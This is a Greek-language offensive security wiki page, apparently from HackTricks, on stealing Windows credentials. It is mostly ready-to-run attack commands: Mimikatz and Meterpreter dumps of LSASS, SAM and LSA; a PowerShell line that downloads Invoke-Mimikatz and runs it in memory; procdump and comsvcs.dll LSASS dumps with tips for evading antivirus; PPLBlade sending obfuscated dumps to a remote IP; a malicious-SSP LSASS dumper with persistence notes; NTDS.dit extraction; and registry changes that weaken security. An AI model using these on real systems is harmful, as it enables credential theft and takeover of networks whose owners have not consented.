# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Υποκλοπή διαπιστευτηρίων των Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Διαπιστευτήρια με το Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Βρείτε και άλλα πράγματα που μπορεί να κάνει το Mimikatz στη** [**σελίδα αυτή**](credentials-mimikatz.md).

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Μάθετε εδώ για ορισμένες πιθανές προστασίες διαπιστευτηρίων.**](credentials-protections.md) **Αυτές οι προστασίες μπορούν να εμποδίσουν το Mimikatz να εξαγάγει ορισμένα διαπιστευτήρια.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Διαπιστευτήρια με το Meterpreter

Χρησιμοποιήστε το [**πρόσθετο Credentials**](https://github.com/carlospolop/MSF-Credentials) **που** δημιούργησα για να **αναζητήσετε κωδικούς πρόσβασης και κατακερματισμούς** στο σύστημα του θύματος.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Παράκαμψη του AV

### Procdump + Mimikatz

Καθώς το **Procdump της** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**είναι ένα νόμιμο εργαλείο της Microsoft**, το Defender δεν το ανιχνεύει.\
Μπορείτε να χρησιμοποιήσετε αυτό το εργαλείο για να **δημιουργήσετε ένα dump της διεργασίας lsass**, να **κατεβάσετε το dump** και να **εξαγάγετε** τα **διαπιστευτήρια τοπικά** από το dump.

Θα μπορούσατε επίσης να χρησιμοποιήσετε το [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Αυτή η διαδικασία εκτελείται αυτόματα με το [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Σημείωση**: Ορισμένα **AV** ενδέχεται να **ανιχνεύσουν** ως **κακόβουλη** τη χρήση του **procdump.exe για τη δημιουργία dump του lsass.exe**, αυτό συμβαίνει επειδή **ανιχνεύουν** τη συμβολοσειρά **"procdump.exe" και "lsass.exe"**. Επομένως, είναι **λιγότερο ανιχνεύσιμο** να **περάσετε** ως **όρισμα** το **PID** του lsass.exe στο procdump **αντί για** το **όνομα lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Δημιουργία dump του lsass με το **comsvcs.dll**

Μια DLL με το όνομα **comsvcs.dll** , που βρίσκεται στο `C:\Windows\System32`, είναι υπεύθυνη για τη **δημιουργία dump της μνήμης διεργασιών** σε περίπτωση κατάρρευσης. Αυτή η DLL περιλαμβάνει μια **συνάρτηση** με το όνομα **`MiniDumpW`**, η οποία έχει σχεδιαστεί για να καλείται μέσω του `rundll32.exe`.\
Δεν έχει σημασία η χρήση των δύο πρώτων ορισμάτων, αλλά το τρίτο χωρίζεται σε τρία μέρη. Το αναγνωριστικό της διεργασίας για την οποία θα δημιουργηθεί dump αποτελεί το πρώτο μέρος, η θέση του αρχείου dump είναι το δεύτερο και το τρίτο μέρος πρέπει να είναι ακριβώς η λέξη **full**. Δεν υπάρχουν άλλες διαθέσιμες επιλογές.\
Αφού αναλύσει αυτά τα τρία μέρη, η DLL δημιουργεί το αρχείο dump και μεταφέρει σε αυτό τη μνήμη της καθορισμένης διεργασίας.\
Μπορείτε να χρησιμοποιήσετε το **comsvcs.dll** για να δημιουργήσετε dump της διεργασίας lsass, καταργώντας έτσι την ανάγκη αποστολής και εκτέλεσης του procdump. Αυτή η μέθοδος περιγράφεται αναλυτικά στο [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Για την εκτέλεση χρησιμοποιείται η ακόλουθη εντολή:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Μπορείτε να αυτοματοποιήσετε αυτήν τη διαδικασία με το** [**lssasy**](https://github.com/Hackndo/lsassy).

**Επίκληση βάσει ordinal:** Το `rundll32.exe` μπορεί να καλέσει την ίδια εξαγωγή του `comsvcs.dll` ως `#+000024`, αντί να κατονομάσει το `MiniDump`. Στην αναφερόμενη περίπτωση, τα `tasklist` και `find` εντόπισαν το PID του LSASS. Αυτό αλλάζει τη γραμμή εντολών, όχι την απαιτούμενη πρόσβαση για τη δημιουργία dump του LSASS. Το αρχείο εξόδου δεν χρειάζεται να έχει επέκταση `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Απόρριψη μνήμης του lsass με τη Διαχείριση εργασιών**

1. Κάντε δεξί κλικ στη γραμμή εργασιών και επιλέξτε «Διαχείριση εργασιών»
2. Κάντε κλικ στην επιλογή «Περισσότερες λεπτομέρειες»
3. Αναζητήστε τη διεργασία «Local Security Authority Process» στην καρτέλα «Διεργασίες»
4. Κάντε δεξί κλικ στη διεργασία «Local Security Authority Process» και επιλέξτε «Δημιουργία αρχείου ένδειξης σφαλμάτων».

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Απόρριψη μνήμης του lsass με το procdump

Το [Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) είναι ένα δυαδικό αρχείο υπογεγραμμένο από τη Microsoft και αποτελεί μέρος της σουίτας [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Ένα ήδη υπάρχον πλήρες dump κατάρρευσης συστήματος ή ένα συμπιεσμένο αντίγραφό του σε προσβάσιμο φάκελο χρήστη μπορεί να διατηρεί υλικό διαπιστευτηρίων για ανάλυση εκτός σύνδεσης. Ονόματα αρχείων όπως τα `MEMORY.DMP` και `MEMORY.7z` αποτελούν μόνο ενδείξεις για έλεγχο: επαληθεύστε την προέλευση και την πρόσβαση και μην υποθέτετε ότι περιέχουν αξιοποιήσιμα ή τρέχοντα διαπιστευτήρια.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Εξαγωγή διαπιστευτηρίων εκτός σύνδεσης από στιγμιότυπα VM

Ένα αναγνώσιμο αντίγραφο ασφαλείας VM μπορεί να περιλαμβάνει μια αποθηκευμένη **εικόνα μνήμης επισκέπτη**, ακόμη και χωρίς πρόσβαση στο εκτελούμενο guest ή στο LSASS. Για το VMware, εντοπίστε τα μεταδεδομένα στιγμιότυπου `.vmsn` και το συνοδευτικό αρχείο `.vmem`, εφόσον υπάρχει· μην συγχέετε κανένα από τα δύο με μια εικόνα δίσκου `.vmdk`. Το `VMkatz` αναλύει στιγμιότυπα ή εισόδους καταλόγου VM και μπορεί να ανακτήσει [διαπιστευτήρια περιόδων σύνδεσης Windows](credentials-mimikatz.md), όπως hashes και tickets, από τη μνήμη του guest. Μπορεί επίσης να ελέγξει εικονικούς δίσκους για υλικό SAM/LSA. Προϋπόθεση είναι η πρόσβαση στα αρχεία αντιγράφων ασφαλείας, όχι τα δικαιώματα εντοπισμού σφαλμάτων στη ζωντανή VM.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

Το παράδειγμα στο Checkpoint ανέκτησε το NT hash ενός **τοπικού** λογαριασμού Administrator από ένα αυτόνομο στιγμιότυπο VM. Πραγματοποιήθηκε επιτυχής έλεγχος ταυτότητας στον τομέα μόνο αφού επαληθεύτηκε ξεχωριστά η επαναχρησιμοποίηση κωδικού πρόσβασης· ένα τοπικό hash από αντίγραφο ασφαλείας δεν αποτελεί αυτομάτως διαπιστευτήριο τομέα. Σε έναν κεντρικό υπολογιστή με περιορισμένη μνήμη, το VMkatz μπορεί να σαρώσει και να αποδεσμεύσει σελίδες σταδιακά, αλλά η αντιγραφή του στιγμιότυπου σε έναν ισχυρότερο υπολογιστή ανάλυσης μπορεί και πάλι να είναι προτιμότερη.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Απόρριψη μνήμης του lsass με το PPLBlade

Το [**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) είναι ένα εργαλείο απόρριψης μνήμης προστατευμένων διεργασιών, το οποίο υποστηρίζει την απόκρυψη των dump μνήμης και τη μεταφορά τους σε απομακρυσμένους σταθμούς εργασίας χωρίς να αποθηκεύονται στον δίσκο.

**Βασικές λειτουργίες**:

1. Παράκαμψη της προστασίας PPL
2. Απόκρυψη αρχείων dump μνήμης για αποφυγή μηχανισμών ανίχνευσης του Defender βάσει υπογραφών
3. Μεταφόρτωση αποτυπώματος μνήμης με τις μεθόδους μεταφόρτωσης RAW και SMB, χωρίς εγγραφή του στον δίσκο (dump χωρίς αρχεία)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – εξαγωγή μνήμης LSASS μέσω SSP χωρίς MiniDumpWriteDump

Το Ink Dragon χρησιμοποιεί ένα εργαλείο εξαγωγής μνήμης τριών σταδίων με την ονομασία **LalsDumper** , το οποίο δεν καλεί ποτέ το `MiniDumpWriteDump`, οπότε δεν ενεργοποιούνται ποτέ τα hooks του EDR σε αυτό το API:<sup>[[3]](#references)</sup>

1. **Φορτωτής σταδίου 1 (`lals.exe`)** – αναζητά στο `fdp.dll` ένα σύμβολο κράτησης θέσης που αποτελείται από 32 πεζούς χαρακτήρες `d`, το αντικαθιστά με την απόλυτη διαδρομή προς το `rtu.txt`, αποθηκεύει την τροποποιημένη DLL ως `nfdp.dll` και καλεί το `AddSecurityPackageA("nfdp","fdp")`. Αυτό αναγκάζει το **LSASS** να φορτώσει την κακόβουλη DLL ως νέο πάροχο υποστήριξης ασφαλείας (SSP).
2. **Στάδιο 2 μέσα στο LSASS** – όταν το LSASS φορτώνει την `nfdp.dll`, η DLL διαβάζει το `rtu.txt`, εφαρμόζει XOR σε κάθε byte με το `0x20` και αντιστοιχίζει το αποκωδικοποιημένο blob στη μνήμη πριν μεταβιβάσει την εκτέλεση.
3. **Εργαλείο εξαγωγής μνήμης σταδίου 3** – το αντιστοιχισμένο payload επανυλοποιεί τη λογική MiniDump χρησιμοποιώντας **άμεσες κλήσεις συστήματος** , οι οποίες εντοπίζονται από κατακερματισμένα ονόματα API (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Μια ειδική εξαγωγή με όνομα `Tom` ανοίγει το `%TEMP%\<pid>.ddt`, μεταφέρει ένα συμπιεσμένο dump του LSASS στο αρχείο και κλείνει τον χειριστή, ώστε η εξαγωγή δεδομένων να γίνει αργότερα.

Σημειώσεις χειριστή:

* Διατηρήστε τα `lals.exe`, `fdp.dll`, `nfdp.dll` και `rtu.txt` στον ίδιο κατάλογο. Το Στάδιο 1 αντικαθιστά το ενσωματωμένο σύμβολο κράτησης θέσης με την απόλυτη διαδρομή προς το `rtu.txt`, επομένως ο διαχωρισμός τους διακόπτει την αλυσίδα.
* Η καταχώριση γίνεται με την προσθήκη του `nfdp` στο `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Μπορείτε να ορίσετε μόνοι σας αυτήν την τιμή, ώστε το LSASS να επαναφορτώνει το SSP σε κάθε εκκίνηση.
* Τα αρχεία `%TEMP%\*.ddt` είναι συμπιεσμένα dumps. Αποσυμπιέστε τα τοπικά και, στη συνέχεια, τροφοδοτήστε τα στο Mimikatz/Volatility για εξαγωγή διαπιστευτηρίων.
* Για την εκτέλεση του `lals.exe` απαιτούνται δικαιώματα διαχειριστή/SeTcb, ώστε να επιτύχει το `AddSecurityPackageA`· μόλις επιστρέψει η κλήση, το LSASS φορτώνει διαφανώς το κακόβουλο SSP και εκτελεί το Στάδιο 2.
* Η αφαίρεση της DLL από τον δίσκο δεν την απομακρύνει από το LSASS. Διαγράψτε την καταχώριση μητρώου και επανεκκινήστε το LSASS (επανεκκίνηση συστήματος) ή αφήστε την για μακροχρόνια παραμονή.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Εξαγωγή κατακερματισμών SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Εξαγωγή μυστικών LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Εξαγωγή του NTDS.dit από τον στοχευμένο ελεγκτή τομέα (DC)

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Εξαγωγή του ιστορικού κωδικών πρόσβασης του NTDS.dit από τον στοχευμένο DC

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Εμφάνιση του χαρακτηριστικού pwdLastSet για κάθε λογαριασμό του NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Υποκλοπή των SAM και SYSTEM

Αυτά τα αρχεία πρέπει να **βρίσκονται** στο _C:\windows\system32\config\SAM_ και στο _C:\windows\system32\config\SYSTEM._ Ωστόσο, **δεν μπορείτε απλώς να τα αντιγράψετε με τον συνηθισμένο τρόπο** , επειδή είναι προστατευμένα.

### <span class="translation-source-anchor" id="from-registry"></span>Από το μητρώο

Ο ευκολότερος τρόπος για να υποκλέψετε αυτά τα αρχεία είναι να αποκτήσετε ένα αντίγραφο από το μητρώο:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Κατεβάστε** αυτά τα αρχεία στον υπολογιστή σας με Kali και **εξαγάγετε τα hash** χρησιμοποιώντας:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Σκιώδες αντίγραφο τόμου

Μπορείτε να αντιγράψετε προστατευμένα αρχεία χρησιμοποιώντας αυτήν την υπηρεσία. Πρέπει να είστε διαχειριστής.

Για διαφορετική ροή εργασίας με ήδη εκτεθειμένα στιγμιότυπα σε αναγνώσιμο κοινόχρηστο στοιχείο δικτύου, δείτε τις [Προηγούμενες εκδόσεις SMB](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Χρήση του vssadmin

Το δυαδικό αρχείο vssadmin είναι διαθέσιμο μόνο σε εκδόσεις Windows Server

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Μπορείτε, όμως, να κάνετε το ίδιο από το **Powershell**. Ακολουθεί ένα παράδειγμα **αντιγραφής του αρχείου SAM** (χρησιμοποιείται ο σκληρός δίσκος «C:» και το αρχείο αποθηκεύεται στο C:\users\Public), αλλά μπορείτε να το χρησιμοποιήσετε για να αντιγράψετε οποιοδήποτε προστατευμένο αρχείο:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Κώδικας από το βιβλίο: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Τέλος, μπορείτε επίσης να χρησιμοποιήσετε το [**σενάριο PS Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) για να δημιουργήσετε αντίγραφο των SAM, SYSTEM και ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Διαπιστευτήρια Active Directory - NTDS.dit**

Το αρχείο **NTDS.dit** είναι γνωστό ως η καρδιά του **Active Directory** και περιέχει κρίσιμα δεδομένα σχετικά με αντικείμενα χρηστών, ομάδες και τις συμμετοχές τους σε αυτές. Εδώ αποθηκεύονται τα **hash κωδικών πρόσβασης** των χρηστών του τομέα. Αυτό το αρχείο είναι μια βάση δεδομένων **Extensible Storage Engine (ESE)** και βρίσκεται στη διαδρομή **_%SystemRoom%/NTDS/ntds.dit_**.

Σε αυτήν τη βάση δεδομένων διατηρούνται τρεις κύριοι πίνακες:

- **Πίνακας δεδομένων**: Αποθηκεύει λεπτομέρειες σχετικά με αντικείμενα, όπως χρήστες και ομάδες.
- **Πίνακας συνδέσεων**: Παρακολουθεί σχέσεις, όπως τις συμμετοχές σε ομάδες.
- **Πίνακας SD**: Εδώ αποθηκεύονται οι **περιγραφείς ασφαλείας** για κάθε αντικείμενο, διασφαλίζοντας την ασφάλεια και τον έλεγχο πρόσβασης των αποθηκευμένων αντικειμένων.

Η έρευνα του Christoffer Andersson για το επίπεδο βάσης δεδομένων τεκμηριώνει λεπτομερέστερα αυτούς τους πίνακες και τη συμπεριφορά τους ανά έκδοση.<sup>[[8]](#references)</sup>

Τα Windows χρησιμοποιούν το _Ntdsa.dll_ για να αλληλεπιδρούν με αυτό το αρχείο, το οποίο χρησιμοποιείται από το _lsass.exe_. Στη συνέχεια, ένα **μέρος** του αρχείου **NTDS.dit** ενδέχεται να βρίσκεται **στη μνήμη του `lsass`** (πιθανότατα μπορείτε να βρείτε τα δεδομένα στα οποία έγινε τελευταία πρόσβαση, χάρη στη βελτίωση της απόδοσης μέσω μιας **κρυφής μνήμης**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Αποκρυπτογράφηση των hash μέσα στο NTDS.dit

Το hash κρυπτογραφείται τρεις φορές:

1. Αποκρυπτογραφήστε το κλειδί κρυπτογράφησης κωδικών πρόσβασης (**PEK**) χρησιμοποιώντας το **BOOTKEY** και το **RC4**.
2. Αποκρυπτογραφήστε το **hash** χρησιμοποιώντας τα **PEK** και **RC4**.
3. Αποκρυπτογραφήστε το **hash** χρησιμοποιώντας το **DES**.

Το **PEK** έχει την **ίδια τιμή σε κάθε ελεγκτή τομέα**, αλλά είναι **κρυπτογραφημένο** μέσα στο **NTDS.dit** με το ειδικό για τον DC **BOOTKEY** από την ομάδα **SYSTEM** αυτού του ελεγκτή τομέα. Επομένως, για την εξαγωγή διαπιστευτηρίων απαιτούνται τόσο το **NTDS.dit** όσο και το **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Μια ξεχωριστή [τεχνική ανακατεύθυνσης του πίνακα handles του πυρήνα](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) μπορεί να αντιγράψει ένα ήδη ανοιχτό αντικείμενο αρχείου NTDS χωρίς VSS, αλλά απαιτεί μια αυθαίρετη πρωτόγονη δυνατότητα ανάγνωσης/εγγραφής στον πυρήνα του ελεγκτή τομέα.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Αντιγραφή του NTDS.dit με χρήση του Ntdsutil

Διαθέσιμο από τα Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Μπορείτε επίσης να χρησιμοποιήσετε το τέχνασμα του [**αντιγράφου σκιάς τόμου**](#stealing-sam-and-system) για να αντιγράψετε το αρχείο **ntds.dit** . Θυμηθείτε ότι θα χρειαστείτε επίσης ένα αντίγραφο του **αρχείου SYSTEM** (και πάλι, [**εξαγάγετέ το από το μητρώο ή χρησιμοποιήστε το τέχνασμα του αντιγράφου σκιάς τόμου**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Εξαγωγή hash από το NTDS.dit**

Αφού **αποκτήσετε** τα αρχεία **NTDS.dit** και **SYSTEM** , μπορείτε να χρησιμοποιήσετε εργαλεία όπως το _secretsdump.py_ για να **εξαγάγετε τα hash**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Μπορείτε επίσης να τα **εξαγάγετε αυτόματα** χρησιμοποιώντας έναν έγκυρο χρήστη διαχειριστή τομέα:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Για **μεγάλα αρχεία NTDS.dit** , συνιστάται η εξαγωγή τους με το [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Τέλος, μπορείτε επίσης να χρησιμοποιήσετε το **module του metasploit**: _post/windows/gather/credentials/domain_hashdump_ ή το **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Εξαγωγή αντικειμένων τομέα από το NTDS.dit σε βάση δεδομένων SQLite**

Τα αντικείμενα NTDS μπορούν να εξαχθούν σε βάση δεδομένων SQLite με το [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). Εξάγονται όχι μόνο μυστικά, αλλά και ολόκληρα τα αντικείμενα και τα χαρακτηριστικά τους, ώστε να είναι δυνατή η περαιτέρω εξαγωγή πληροφοριών όταν έχει ήδη ανακτηθεί το ακατέργαστο αρχείο NTDS.dit.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

Η ομάδα `SYSTEM` είναι προαιρετική, αλλά επιτρέπει την αποκρυπτογράφηση μυστικών (hash NT και LM, συμπληρωματικά διαπιστευτήρια όπως κωδικοί πρόσβασης απλού κειμένου, κλειδιά Kerberos ή εμπιστοσύνης, ιστορικό κωδικών πρόσβασης NT και LM). Μαζί με άλλες πληροφορίες, εξάγονται τα εξής δεδομένα: λογαριασμοί χρηστών και μηχανημάτων με τα hash τους, σημαίες UAC, χρονικές σημάνσεις τελευταίας σύνδεσης και αλλαγής κωδικού πρόσβασης, περιγραφές λογαριασμών, ονόματα, UPN, SPN, ομάδες και αναδρομικές συμμετοχές, δέντρο και συμμετοχές οργανωτικών μονάδων, αξιόπιστοι τομείς με τον τύπο, την κατεύθυνση και τα χαρακτηριστικά των σχέσεων εμπιστοσύνης...

## Lazagne

Κατεβάστε το εκτελέσιμο αρχείο από [εδώ](https://github.com/AlessandroZ/LaZagne/releases). μπορείτε να χρησιμοποιήσετε αυτό το εκτελέσιμο αρχείο για να εξαγάγετε διαπιστευτήρια από διάφορα λογισμικά.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Άλλα εργαλεία για την εξαγωγή διαπιστευτηρίων από τα SAM και LSASS

### Windows Credentials Editor (WCE)

Αυτό το εργαλείο μπορεί να χρησιμοποιηθεί για την εξαγωγή διαπιστευτηρίων από τη μνήμη. Κατεβάστε το από: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Εξαγωγή διαπιστευτηρίων από το αρχείο SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Εξαγωγή διαπιστευτηρίων από το αρχείο SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Κατεβάστε το από:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) και απλώς **εκτελέστε το** για να εξαχθούν οι κωδικοί πρόσβασης.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Εξόρυξη ανενεργών περιόδων λειτουργίας RDP και αποδυνάμωση των μηχανισμών ασφαλείας

Το FinalDraft RAT της Ink Dragon περιλαμβάνει ένα tasker `DumpRDPHistory`, οι τεχνικές του οποίου είναι χρήσιμες για κάθε red teamer:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Συλλογή τηλεμετρίας τύπου DumpRDPHistory

* **Εξερχόμενοι προορισμοί RDP** – αναλύστε κάθε user hive στη θέση `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Κάθε δευτερεύον κλειδί αποθηκεύει το όνομα του διακομιστή, το `UsernameHint` και τη χρονική σήμανση της τελευταίας εγγραφής. Μπορείτε να αναπαραγάγετε τη λογική του FinalDraft με το PowerShell:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Ενδείξεις εισερχόμενων συνδέσεων RDP** – αναζητήστε στο αρχείο καταγραφής `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` τα αναγνωριστικά συμβάντων **21** (επιτυχής σύνδεση) και **25** (αποσύνδεση), για να χαρτογραφήσετε ποιος διαχειρίστηκε το σύστημα:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Αφού μάθετε ποιος Domain Admin συνδέεται τακτικά, κάντε dump του LSASS (με LalsDumper/Mimikatz) όσο η **αποσυνδεδεμένη** συνεδρία του παραμένει ενεργή. Η εναλλακτική χρήση CredSSP + NTLM αφήνει το verifier και τα token του στο LSASS, τα οποία μπορούν έπειτα να επαναχρησιμοποιηθούν μέσω SMB/WinRM για την απόκτηση του `NTDS.dit` ή για την εγκαθίδρυση μηχανισμού persistence σε ελεγκτές τομέα.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Υποβαθμίσεις μητρώου που στοχεύει το FinalDraft

Το ίδιο implant αλλοιώνει επίσης αρκετά κλειδιά μητρώου, ώστε να διευκολύνει την κλοπή διαπιστευτηρίων:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
